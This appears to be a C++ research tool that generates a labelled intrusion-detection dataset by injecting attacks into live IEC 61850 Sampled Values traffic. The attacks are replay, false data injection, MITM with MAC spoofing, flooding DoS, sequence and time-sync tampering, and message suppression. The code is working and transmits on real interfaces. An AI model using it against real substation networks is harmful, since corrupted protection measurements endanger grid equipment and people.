#define main sv_attacker_cli_main
#include "sv_attacker.cpp"
#undef main

struct DatasetStage {
    Scenario scenario;
    std::string mode;
    std::string label;
    double duration_sec;
    bool attack;
};

struct DelayedFrame {
    std::chrono::high_resolution_clock::time_point release_at;
    std::vector<uint8_t> frame;
    CsvRow csv_row;
};

struct DatasetRuntime {
    std::deque<std::vector<uint8_t>> replay_buffer;
    std::vector<std::vector<uint8_t>> replay_snapshot;
    size_t replay_cursor = 0;
    bool replay_snapshot_taken = false;
    std::deque<DelayedFrame> delay_queue;
    int dm_packet_counter = 0;
    std::vector<size_t> dm_channels = random_channel_subset();
    int msg_suppress_drop_remaining = 5;
    bool msg_suppress_mark_next = false;
    int msg_suppress_forward_remaining = 0;
    std::string per_frame_label;
    std::optional<std::array<uint8_t, 6>> spoof_mac;
};

std::string dataset_label(Scenario scenario, const std::string& mode) {
    (void)mode;
    return scenario_name(scenario);
}

std::vector<DatasetStage> build_dataset_schedule() {
    // Balanced 4-class schedule targeting ~50-55k rows per class.
    //
    // Estimated rows/s  (at ~4000 pps capture):
    //   Normal / DM / FDI / MITM / Replay / Seq / Delay / TimeSync  →  4 000
    //   MsgSupp  (≈50 % drop)                                       →  2 000
    //   DoS / PacketFlood  (thread, ~100 µs sleep_until)            → 23 000
    //
    // Each 0.10 s gap stage contributes ~400 normal rows.
    // 31 gaps → 12 400 normal rows from gaps alone.
    //
    // Normal class  = gaps + initial(10.0s) + final(0.5s)
    //                 12 400 + 40 000 + 2 000 = 54 400
    //
    // Traffic class = DoS(3×0.55s×23k) + Flood(0.55s×23k)
    //                 37 950 + 12 650 ≈ 50 600
    //
    // Manipulation  = DM(11×0.48s×4k) + FDI(2×2.20s×4k) + MITM(5×0.65s×4k)
    //                 21 120 + 17 600 + 13 000 = 51 720
    //
    // Timing/Protocol = Replay(3×1.0s×4k) + Seq(4×0.5s×4k) + Delay(2×1.5s×4k)
    //                   + TimeSync(2×1.3s×4k) + MsgSupp(5.0s×2k)
    //                   12 000 + 8 000 + 12 000 + 10 400 + 10 000 = 52 400

    const double GAP = 0.10;

    std::vector<DatasetStage> stages;

    auto add_category = [&](Scenario scenario, const std::vector<std::string>& modes, double attack_dur) {
        for (size_t i = 0; i < modes.size(); ++i) {
            stages.push_back({scenario, modes[i], scenario_name(scenario), attack_dur, true});
            if (i < modes.size() - 1)
                stages.push_back({Scenario::NONE, "", "normal", GAP, false});
        }
        stages.push_back({Scenario::NONE, "", "normal", GAP, false});
    };

    auto add_repeated = [&](Scenario scenario, const std::string& mode, double duration, int count) {
        for (int i = 0; i < count; ++i) {
            stages.push_back({scenario, mode, scenario_name(scenario), duration, true});
            if (i < count - 1)
                stages.push_back({Scenario::NONE, "", "normal", GAP, false});
        }
        stages.push_back({Scenario::NONE, "", "normal", GAP, false});
    };

    // Initial Normal Traffic
    stages.push_back({Scenario::NONE, "", "normal", 10.0, false});

    // 1. Data Manipulation (11 Modes → 5.28 s)
    add_category(Scenario::DATA_MANIPULATION, {
        "scale", "offset", "negate", "noise", "step",
        "ramp", "phase_shift", "harmonic_injection",
        "phase_swap_ab", "phase_swap_ac", "fault_simulation"
    }, 0.48);

    // 2. Replay Attack (3 × 1.0 s)
    add_repeated(Scenario::REPLAY, "cycle", 1.0, 3);

    // 3. Sequence Manipulation (4 Modes → 2.0 s)
    add_category(Scenario::SEQUENCE_MANIPULATION, {"random", "zero", "jump", "max"}, 0.50);

    // 4. DoS (3 Modes × 0.55 s = 1.65 s @ ~23k rows/s → ~37 950 rows)
    add_category(Scenario::DENIAL_OF_SERVICE, {"extreme_value_flood", "valid_sv_flood", "zero_value_flood"}, 0.8);

    // 5. False Data Injection (2 × 2.20 s)
    add_repeated(Scenario::FALSE_INJECTION, "", 2.20, 2);

    // 6. Man-in-the-Middle (5 Modes × 0.65 s = 3.25 s)
    add_category(Scenario::MAN_IN_THE_MIDDLE, {"scale", "offset", "negate", "noise", "phase_shift"}, 0.65);

    // 7. Packet Flooding (0.55 s @ ~23k rows/s → ~12 650 rows;
    //                      total Traffic: 37 950 + 12 650 ≈ 50 600)
    stages.push_back({Scenario::PACKET_FLOODING, "", "packet_flooding", 1.6, true});
    stages.push_back({Scenario::NONE, "", "normal", GAP, false});

    // 8. Delay Attack (2 × 1.5 s)
    add_repeated(Scenario::DELAY, "fixed", 1.5, 2);

    // 9. Time Synchronization Attack (2 × 1.3 s)
    stages.push_back({Scenario::TIME_SYNC_ATTACK, "", "time_sync_attack", 1.3, true});
    stages.push_back({Scenario::NONE, "", "normal", GAP, false});
    stages.push_back({Scenario::TIME_SYNC_ATTACK, "", "time_sync_attack", 1.3, true});

    // 10. Msg Suppression Attack (5.0 s)
    stages.push_back({Scenario::MSG_SUPPRESSION, "", "msg_suppression", 5.0, true});

    // Final Normal Traffic
    stages.push_back({Scenario::NONE, "", "normal", 0.5, false});

    // ── Repeat schedule for second round (doubles dataset, preserves 4-class balance) ──
    auto first_pass = stages;
    stages.insert(stages.end(), first_pass.begin(), first_pass.end());

    return stages;
}

double total_schedule_seconds(const std::vector<DatasetStage>& stages) {
    double total = 0.0;
    for (const auto& stage : stages) total += stage.duration_sec;
    return total;
}

void reset_stage_state(DatasetRuntime& rt, const DatasetStage& stage) {
    rt.dm_packet_counter = 0;
    rt.dm_channels = random_channel_subset();
    g_ramp_value = 0.0f;

    if (stage.scenario == Scenario::REPLAY) {
        rt.replay_snapshot.clear();
        rt.replay_cursor = 0;
        rt.replay_snapshot_taken = false;
    }

    if (stage.scenario != Scenario::DELAY) {
        rt.delay_queue.clear();
    }

    if (stage.scenario == Scenario::MSG_SUPPRESSION) {
        rt.msg_suppress_drop_remaining = rand_int(5, 10);
        rt.msg_suppress_mark_next = false;
        rt.msg_suppress_forward_remaining = 0;
    }
    rt.spoof_mac = (stage.scenario == Scenario::MAN_IN_THE_MIDDLE)
        ? std::optional<std::array<uint8_t, 6>>(random_mac())
        : std::nullopt;
    rt.per_frame_label.clear();
}

std::string classify_scenario(Scenario s, bool attack) {
    if (!attack) return "Normal";
    switch (s) {
        case Scenario::FALSE_INJECTION:
        case Scenario::MAN_IN_THE_MIDDLE:
        case Scenario::DATA_MANIPULATION:
            return "Manipulation";
        case Scenario::DENIAL_OF_SERVICE:
        case Scenario::PACKET_FLOODING:
            return "Traffic";
        case Scenario::REPLAY:
        case Scenario::DELAY:
        case Scenario::MSG_SUPPRESSION:
        case Scenario::TIME_SYNC_ATTACK:
        case Scenario::SEQUENCE_MANIPULATION:
            return "Timing/Protocol";
        default:
            return "";
    }
}

void add_data_manipulation_frame(const DatasetStage& stage, const Config& cfg,
                                 DatasetRuntime& rt, const L2Fields& fields,
                                 std::vector<OutFrame>& out) {
    int smp_rate_val = fields.apdu.smpRate > 0 ? fields.apdu.smpRate : 4000;
    double phase_shift_rad = cfg.phase_shift_deg * M_PI / 180.0;
    auto base_samples = samples_from_fields(fields);

    std::vector<float> mutated_all;
    if (stage.mode == "phase_swap_ab") {
        mutated_all = base_samples;
        swap_phases(mutated_all, 0, 1);
        swap_phases(mutated_all, 4, 5);
    } else if (stage.mode == "phase_swap_ac") {
        mutated_all = base_samples;
        swap_phases(mutated_all, 0, 2);
        swap_phases(mutated_all, 4, 6);
    } else {
        mutated_all = mutate_samples(base_samples, stage.mode,
                                     rand_real(1.5, 3.0),
                                     rand_real(50.0, 100.0),
                                     rand_real(-1000.0, 1000.0),
                                     cfg.freq_hz,
                                     fields.apdu.smpCnt,
                                     smp_rate_val,
                                     phase_shift_rad,
                                     cfg.harmonic_frac);
    }

    std::vector<float> mutated = apply_selected_channels(base_samples, mutated_all, rt.dm_channels);
    auto frame = fields.frame;
    if (!patch_samples(frame, fields, mutated)) {
        frame = build_l2_frame_from_fields(fields, mutated, fields.apdu.smpCnt);
    }

    out.push_back({std::move(frame), [&]() {
        CsvRow r = make_csv_row(fields, stage.label, mutated);
        r.classification = classify_scenario(stage.scenario, stage.attack);
        return r;
    }()});
    ++rt.dm_packet_counter;
}

void add_false_injection_frame(const L2Fields& fields,
                               std::vector<OutFrame>& out,
                               const std::string& classification) {
    int smp_rate_val = fields.apdu.smpRate > 0 ? fields.apdu.smpRate : 80;
    double angle = 2.0 * M_PI * (fields.apdu.smpCnt % smp_rate_val) / smp_rate_val;
    float i_peak = 141.4f;
    float v_peak = 155563.0f;
    std::vector<float> sine_samples = {
        static_cast<float>(i_peak * std::sin(angle)),
        static_cast<float>(i_peak * std::sin(angle - 2.0943951023931953)),
        static_cast<float>(i_peak * std::sin(angle + 2.0943951023931953)),
        0.0f,
        static_cast<float>(v_peak * std::sin(angle)),
        static_cast<float>(v_peak * std::sin(angle - 2.0943951023931953)),
        static_cast<float>(v_peak * std::sin(angle + 2.0943951023931953)),
        0.0f
    };

    auto frame = fields.frame;
    bool patched = patch_samples(frame, fields, sine_samples);
    if (!patch_smp_synch(frame, fields, 1)) patched = false;
    if (!patched) {
        frame = build_l2_frame_from_fields(fields, sine_samples, fields.apdu.smpCnt,
                                           std::nullopt, 1);
    }

    out.push_back({std::move(frame), [&]() {
        CsvRow r = make_csv_row(fields, "false_injection", sine_samples);
        r.classification = classification;
        return r;
    }()});
}

void run_dataset_generator(const Config& cfg) {
    std::vector<DatasetStage> stages = build_dataset_schedule();
    double total_sec = total_schedule_seconds(stages);

    char errbuf[PCAP_ERRBUF_SIZE];
    pcap_t* forward_handle = pcap_open_live(cfg.forward_iface.c_str(), 65535, 1, 1, errbuf);
    if (!forward_handle) {
        std::cerr << "[error] failed to open forward device: " << errbuf << std::endl;
        return;
    }

    pcap_t* flood_handle = pcap_open_live(cfg.forward_iface.c_str(), 65535, 1, 1, errbuf);
    if (!flood_handle) {
        std::cerr << "[error] failed to open flood device: " << errbuf << std::endl;
        pcap_close(forward_handle);
        return;
    }

    std::unique_ptr<CsvLogger> logger;
    if (cfg.enable_csv) logger = std::make_unique<CsvLogger>(cfg.csv_path, cfg.csv_queue_size);

    pcap_t* capture_handle = open_capture_handle(cfg.capture_iface, errbuf);
    if (!capture_handle) {
        std::cerr << "[error] failed to open capture device: " << errbuf << std::endl;
        pcap_close(forward_handle);
        pcap_close(flood_handle);
        return;
    }

    std::cout << "[dataset] balanced schedule: initial=10.0s, DM=11x0.48s, replay=3x1.0s, seq=4x0.50s, dos=3x0.55s, fdi=2x2.20s, mitm=5x0.65s, flood=0.55s, delay=2x1.5s, timesync=2x1.3s, msg_suppress=5.0s, final=0.5s\n";
    std::cout << "[dataset] stages=" << stages.size() << " total=" << total_sec << "s\n";
    std::cout << "[dataset] capture=" << cfg.capture_iface << "\n";
    std::cout << "[dataset] forward=" << cfg.forward_iface << "\n";
    if (cfg.enable_csv) std::cout << "[dataset] csv=" << cfg.csv_path << "\n";

    DatasetRuntime rt;

    // ── Flood thread infrastructure (DoS / PacketFlooding) ──────────────
    std::thread flood_thread;
    std::atomic<bool> flood_active{false};
    bool flood_running = false;
    struct { std::mutex mtx; L2Fields fields; bool valid = false; } flood_template;

    auto start_dos_flood = [&](const std::string& mode, const std::string& label) {
        flood_thread = std::thread([&, mode, label]() {
            int local_smp = 0;
            CsvRow row;
            row.source = cfg.src_mac;
            row.destination = cfg.dst_mac;
            row.type = "0x88ba";
            row.appId = std::to_string(cfg.app_id);
            row.confRev = "1";
            row.smpSynch = "2";
            row.smpRate = std::to_string(cfg.smp_rate);
            row.attack = label;
            row.classification = "Traffic";
            auto next = std::chrono::steady_clock::now();
            while (flood_active) {
                std::vector<uint8_t> frame;
                std::vector<float> vals(8, 0.0f);
                int cur_smp = local_smp;
                if (mode == "zero_value_flood") {
                } else if (mode == "extreme_value_flood") {
                    vals.assign(8, 99999.0f);
                } else {
                    float value = random_choice(std::vector<float>{100.0f, 141.4f, 99999.0f});
                    vals.assign(8, value);
                }
                frame = build_synthetic_frame(cfg.src_mac, cfg.dst_mac, cfg.app_id,
                                              cur_smp, vals,
                                              SV_ETHERTYPE, cfg.sv_id, cfg.dat_set, cfg.smp_rate);
                local_smp = (local_smp + 1) % SV_WRAP_DEFAULT;
                row.length = std::to_string(frame.size());
                row.svID = cfg.sv_id;
                row.datSet = cfg.dat_set;
                row.smpCnt = std::to_string(cur_smp);
                row.refrTm = timestamp_to_string(current_timestamp_float());
                for (size_t j = 0; j < 8; ++j)
                    row.channels[j] = j < vals.size() ? float_to_string(vals[j]) : "0.000";
                send_frame(flood_handle, frame, logger.get(), row);
                next += std::chrono::microseconds(80);
                std::this_thread::sleep_until(next);
            }
        });
    };

    auto start_packet_flood = [&](const std::string& label) {
        std::lock_guard<std::mutex> lk(flood_template.mtx);
        L2Fields tmpl = flood_template.fields;
        bool valid = flood_template.valid;
        flood_thread = std::thread([&, tmpl, valid, label]() {
            if (!valid) return;
            int cnt = tmpl.apdu.smpCnt;
            CsvRow base_row;
            base_row.source = tmpl.src_mac;
            base_row.destination = tmpl.dst_mac;
            base_row.type = "0x88ba";
            base_row.appId = std::to_string(tmpl.app_id);
            base_row.length = std::to_string(tmpl.frame.size());
            base_row.svID = tmpl.apdu.svID;
            base_row.datSet = tmpl.apdu.datSet;
            base_row.confRev = value_or_na(tmpl.apdu.confRev);
            base_row.smpSynch = value_or_na(tmpl.apdu.smpSynch);
            base_row.smpRate = value_or_na(tmpl.apdu.smpRate);
            base_row.attack = label;
            base_row.classification = "Traffic";
            for (size_t i = 0; i < base_row.channels.size(); ++i)
                base_row.channels[i] = i < tmpl.apdu.samples.size() ? float_to_string(tmpl.apdu.samples[i]) : "N/A";
            auto next = std::chrono::steady_clock::now();
            while (flood_active) {
                cnt = (cnt + 1) % SV_WRAP_DEFAULT;
                auto ts_bytes = make_timestamp_hires();
                L2Fields mod = tmpl;
                mod.apdu.smpCnt = cnt;
                mod.apdu.refrTm_bytes = ts_bytes;
                auto dup = build_l2_frame_from_fields(mod, samples_from_fields(tmpl), cnt);
                uint32_t secs = (static_cast<uint32_t>(ts_bytes[0]) << 24) |
                                (static_cast<uint32_t>(ts_bytes[1]) << 16) |
                                (static_cast<uint32_t>(ts_bytes[2]) <<  8) |
                                 static_cast<uint32_t>(ts_bytes[3]);
                uint32_t frac24 = (static_cast<uint32_t>(ts_bytes[4]) << 16) |
                                  (static_cast<uint32_t>(ts_bytes[5]) <<  8) |
                                   static_cast<uint32_t>(ts_bytes[6]);
                double ts = static_cast<double>(secs) + static_cast<double>(frac24) / 16777216.0;
                CsvRow copy_row = base_row;
                copy_row.smpCnt = std::to_string(cnt);
                copy_row.refrTm = timestamp_to_string(ts);
                copy_row.length = std::to_string(dup.size());
                send_frame(flood_handle, dup, logger.get(), copy_row);
                next += std::chrono::microseconds(80);
                std::this_thread::sleep_until(next);
            }
        });
    };

    auto stop_flood = [&]() {
        flood_active = false;
        if (flood_thread.joinable()) flood_thread.join();
        flood_running = false;
    };

    size_t stage_index = 0;
    auto start = std::chrono::high_resolution_clock::now();
    auto stage_start = start;
    auto last_status = start;
    uint64_t captured = 0, forwarded = 0, dropped = 0, parse_errors = 0;
    reset_stage_state(rt, stages[stage_index]);
    std::cout << "[dataset] stage 0/" << (stages.size() - 1) << " " << stages[stage_index].label << "\n";

    while (stage_index < stages.size()) {
        auto now = std::chrono::high_resolution_clock::now();
        double stage_elapsed = std::chrono::duration<double>(now - stage_start).count();
        if (stage_elapsed >= stages[stage_index].duration_sec) {
            // Stop flood thread if leaving a DoS/PacketFlooding stage
            bool was_flood = flood_running;
            if (flood_running) stop_flood();
            // Drain stale captured packets accumulated in Npcap kernel buffer during flood
            if (was_flood) {
                struct pcap_pkthdr* dhdr;
                const uint8_t* ddata;
                int drain = 0;
                while (pcap_next_ex(capture_handle, &dhdr, &ddata) > 0 && drain < 5000)
                    ++drain;
            }
            ++stage_index;
            if (stage_index >= stages.size()) break;
            // Start flood thread if entering a DoS/PacketFlooding stage
            if (stage_index < stages.size()) {
                const auto& next_stage = stages[stage_index];
                if (next_stage.scenario == Scenario::DENIAL_OF_SERVICE) {
                    flood_active = true;
                    flood_running = true;
                    start_dos_flood(next_stage.mode, next_stage.label);
                } else if (next_stage.scenario == Scenario::PACKET_FLOODING) {
                    flood_active = true;
                    flood_running = true;
                    start_packet_flood(next_stage.label);
                }
            }
            stage_start = now;
            reset_stage_state(rt, stages[stage_index]);
            std::cout << "[dataset] stage " << stage_index << "/" << (stages.size() - 1)
                      << " " << stages[stage_index].label << "\n";
            continue;
        }

        struct pcap_pkthdr* pkt_header = nullptr;
        const uint8_t* pkt_data = nullptr;
        int res = pcap_next_ex(capture_handle, &pkt_header, &pkt_data);
        if (res <= 0 || !pkt_header || !pkt_data || pkt_header->caplen == 0) continue;
        if (!is_sv_packet(pkt_data, pkt_header->caplen)) continue;
        ++captured;

        L2Fields fields;
        if (!parse_l2_fields(pkt_data, pkt_header->caplen, fields, true)) {
            ++parse_errors;
            continue;
        }
        if (fields.app_id != TARGET_SV_APP_ID) {
            ++dropped;
            continue;
        }

        // Update flood template for packet flooding
        {
            std::lock_guard<std::mutex> lk(flood_template.mtx);
            flood_template.fields = fields;
            flood_template.valid = true;
        }

        const DatasetStage& stage = stages[stage_index];
        std::string classification = classify_scenario(stage.scenario, stage.attack);
        std::vector<OutFrame> out_frames;

        if (!stage.attack) {
            rt.replay_buffer.push_back(fields.frame);
            if (rt.replay_buffer.size() > 500) rt.replay_buffer.pop_front();
            CsvRow r = make_csv_row(fields, "normal");
            r.classification = classification;
            out_frames.push_back({fields.frame, std::move(r)});
        } else if (stage.scenario == Scenario::DATA_MANIPULATION) {
            add_data_manipulation_frame(stage, cfg, rt, fields, out_frames);
        } else if (stage.scenario == Scenario::REPLAY) {
            if (!rt.replay_snapshot_taken && !rt.replay_buffer.empty()) {
                rt.replay_snapshot.assign(rt.replay_buffer.begin(), rt.replay_buffer.end());
                rt.replay_cursor = 0;
                rt.replay_snapshot_taken = true;
            }
            if (rt.replay_snapshot_taken) {
                std::vector<uint8_t> replay_frame = rt.replay_snapshot[rt.replay_cursor];
                rt.replay_cursor = (rt.replay_cursor + 1) % rt.replay_snapshot.size();
                CsvRow row;
                parse_l2_fields(replay_frame.data(), replay_frame.size(), fields, true);
                if (!fields.apdu.samples.empty())
                    row = make_csv_row(fields, stage.label, fields.apdu.samples);
                else
                    row = make_csv_row(fields, stage.label);
                row.classification = classification;
                out_frames.push_back({std::move(replay_frame), std::move(row)});
            } else {
                ++dropped;
                continue;
            }
        } else if (stage.scenario == Scenario::SEQUENCE_MANIPULATION) {
            int cur = (std::max)(0, fields.apdu.smpCnt);
            int next = cur;
            if (stage.mode == "rollback") next = (cur - rollback_offset + SV_WRAP_DEFAULT) % SV_WRAP_DEFAULT;
            else if (stage.mode == "jump") next = (cur + rand_int(50, 500)) % SV_WRAP_DEFAULT;
            else if (stage.mode == "zero") next = 0;
            else if (stage.mode == "random") next = rand_int(0, SV_WRAP_DEFAULT - 1);
            else if (stage.mode == "max") next = SV_WRAP_DEFAULT - 1;
            fields.apdu.smpCnt = next;
            auto frame = fields.frame;
            if (!patch_smp_cnt(frame, fields, next)) {
                frame = build_l2_frame_from_fields(fields, samples_from_fields(fields), next);
            }
            out_frames.push_back({std::move(frame), [&]() {
                CsvRow r = make_csv_row(fields, stage.label);
                r.classification = classification;
                return r;
            }()});
        } else if (stage.scenario == Scenario::DENIAL_OF_SERVICE) {
            ++dropped;
            continue;
        } else if (stage.scenario == Scenario::FALSE_INJECTION) {
            add_false_injection_frame(fields, out_frames, classification);
        } else if (stage.scenario == Scenario::MAN_IN_THE_MIDDLE) {
            auto samples = mutate_samples(samples_from_fields(fields), stage.mode,
                                           rand_real(0.7, 1.3),
                                           rand_real(-50.0, 50.0),
                                           rand_real(-1000.0, 1000.0),
                                           cfg.freq_hz,
                                           fields.apdu.smpCnt,
                                           fields.apdu.smpRate > 0 ? fields.apdu.smpRate : 4000,
                                           cfg.phase_shift_deg * M_PI / 180.0,
                                           cfg.harmonic_frac);
            auto frame = fields.frame;
            if (rt.spoof_mac && frame.size() >= 12) {
                std::copy(rt.spoof_mac->begin(), rt.spoof_mac->end(), frame.begin() + 6);
                fields.src_mac = mac_to_string(rt.spoof_mac->data());
            }
            if (patch_samples(frame, fields, samples)) {
                CsvRow r = make_csv_row(fields, stage.label, samples);
                r.classification = classification;
                out_frames.push_back({std::move(frame), std::move(r)});
            } else {
                CsvRow r = make_csv_row(fields, stage.label, samples);
                r.classification = classification;
                out_frames.push_back({build_l2_frame_from_fields(fields, samples, fields.apdu.smpCnt, rt.spoof_mac), std::move(r)});
            }
        } else if (stage.scenario == Scenario::PACKET_FLOODING) {
            ++dropped;
            continue;
        } else if (stage.scenario == Scenario::DELAY) {
            rt.delay_queue.push_back({
                std::chrono::high_resolution_clock::now() +
                    std::chrono::milliseconds(cfg.delay_ms),
                fields.frame,
                [&]() { CsvRow r = make_csv_row(fields, stage.label); r.classification = classification; return r; }()});

            auto now = std::chrono::high_resolution_clock::now();
            while (!rt.delay_queue.empty() && rt.delay_queue.front().release_at <= now) {
                out_frames.push_back({std::move(rt.delay_queue.front().frame), std::move(rt.delay_queue.front().csv_row)});
                rt.delay_queue.pop_front();
            }
            if (out_frames.empty()) {
                ++dropped;
                continue;
            }
        } else if (stage.scenario == Scenario::TIME_SYNC_ATTACK) {
            auto frame = fields.frame;
            int synch = 0;
            fields.apdu.smpSynch = synch;
            if (!patch_smp_synch(frame, fields, synch)) {
                frame = build_l2_frame_from_fields(fields, samples_from_fields(fields),
                                                   fields.apdu.smpCnt, std::nullopt, synch);
            }
            int skew_ms = rand_int(1, 2);
            patch_refr_tm(frame, fields, skew_ms, true);
            out_frames.push_back({std::move(frame), [&]() {
                CsvRow r = make_csv_row(fields, stage.label);
                r.classification = classification;
                return r;
            }()});
        } else if (stage.scenario == Scenario::MSG_SUPPRESSION) {
            if (rt.msg_suppress_drop_remaining > 0) {
                --rt.msg_suppress_drop_remaining;
                if (rt.msg_suppress_drop_remaining == 0) {
                    rt.msg_suppress_mark_next = true;
                    rt.msg_suppress_forward_remaining = rand_int(3, 8);
                }
                ++dropped;
                continue;
            } else if (rt.msg_suppress_mark_next) {
                out_frames.push_back({fields.frame, [&]() {
                    CsvRow r = make_csv_row(fields, "msg_suppression");
                    r.classification = classification;
                    return r;
                }()});
                rt.msg_suppress_mark_next = false;
            } else if (rt.msg_suppress_forward_remaining > 0) {
                out_frames.push_back({fields.frame, [&]() {
                    CsvRow r = make_csv_row(fields, "normal");
                    r.classification = classification;
                    return r;
                }()});
                --rt.msg_suppress_forward_remaining;
                if (rt.msg_suppress_forward_remaining == 0) {
                    rt.msg_suppress_drop_remaining = rand_int(5, 10);
                }
                rt.per_frame_label = "normal";
            }
        }

        for (auto& of : out_frames) {
            if (send_frame(forward_handle, of.frame, logger.get(), of.csv_row)) ++forwarded;
            else ++dropped;
        }

        now = std::chrono::high_resolution_clock::now();
        if (now - last_status >= std::chrono::seconds(2)) {
            double elapsed = std::chrono::duration<double>(now - start).count();
            std::cout << "[dataset] t=" << std::fixed << std::setprecision(1) << elapsed
                      << "/" << total_sec << "s stage=" << stage.label
                      << " captured=" << captured
                      << " forwarded=" << forwarded
                      << " dropped=" << dropped
                      << " parse_errors=" << parse_errors << "\n";
            last_status = now;
        }
    }

    stop_flood();
    pcap_close(flood_handle);
    pcap_close(capture_handle);
    pcap_close(forward_handle);
    if (logger) {
        logger->stop();
        std::cout << "[csv] queued=" << logger->get_queued_count()
                  << " logged=" << logger->get_logged_count()
                  << " csv_dropped=" << logger->get_dropped_count()
                  << " file=" << cfg.csv_path << "\n";
    }
    std::cout << "[dataset] complete: captured=" << captured
              << " forwarded=" << forwarded
              << " dropped=" << dropped
              << " parse_errors=" << parse_errors << "\n";
}

void print_dataset_usage() {
    std::cout << "Usage: dataset_generator [options]\n"
              << "  --iface <device>           Capture interface\n"
              << "  --forward-iface <device>   Forward/transmit interface\n"
              << "  --packet-csv <path>        CSV output path (default: sv_dataset.csv)\n"
              << "  --csv-queue-size <n>       Max queued CSV packets; 0 means unlimited\n"
              << "  --delay-ms <n>             Delay attack latency (default: 50)\n"
              << "  --src-mac <mac>            Source MAC for generated DoS frames\n"
              << "  --dst-mac <mac>            Destination MAC for generated DoS frames\n"
              << "  --list-interfaces          Print Npcap interfaces\n";
}

int main(int argc, char* argv[]) {
    Config cfg;
    cfg.csv_path = "sv_dataset.csv";
    cfg.enable_csv = true;

    for (int i = 1; i < argc; ++i) {
        std::string arg = argv[i];
        if (arg == "--iface" && i + 1 < argc) cfg.capture_iface = argv[++i];
        else if (arg == "--forward-iface" && i + 1 < argc) cfg.forward_iface = argv[++i];
        else if (arg == "--packet-csv" && i + 1 < argc) cfg.csv_path = argv[++i];
        else if (arg == "--csv-queue-size" && i + 1 < argc) cfg.csv_queue_size = static_cast<size_t>(std::stoull(argv[++i]));
        else if (arg == "--delay-ms" && i + 1 < argc) cfg.delay_ms = std::stoi(argv[++i]);
        else if (arg == "--src-mac" && i + 1 < argc) cfg.src_mac = argv[++i];
        else if (arg == "--dst-mac" && i + 1 < argc) cfg.dst_mac = argv[++i];
        else if (arg == "--list-interfaces") {
            return sv_attacker_cli_main(argc, argv);
        } else if (arg == "--help" || arg == "-h") {
            print_dataset_usage();
            return 0;
        }
    }

    run_dataset_generator(cfg);
    return 0;
}
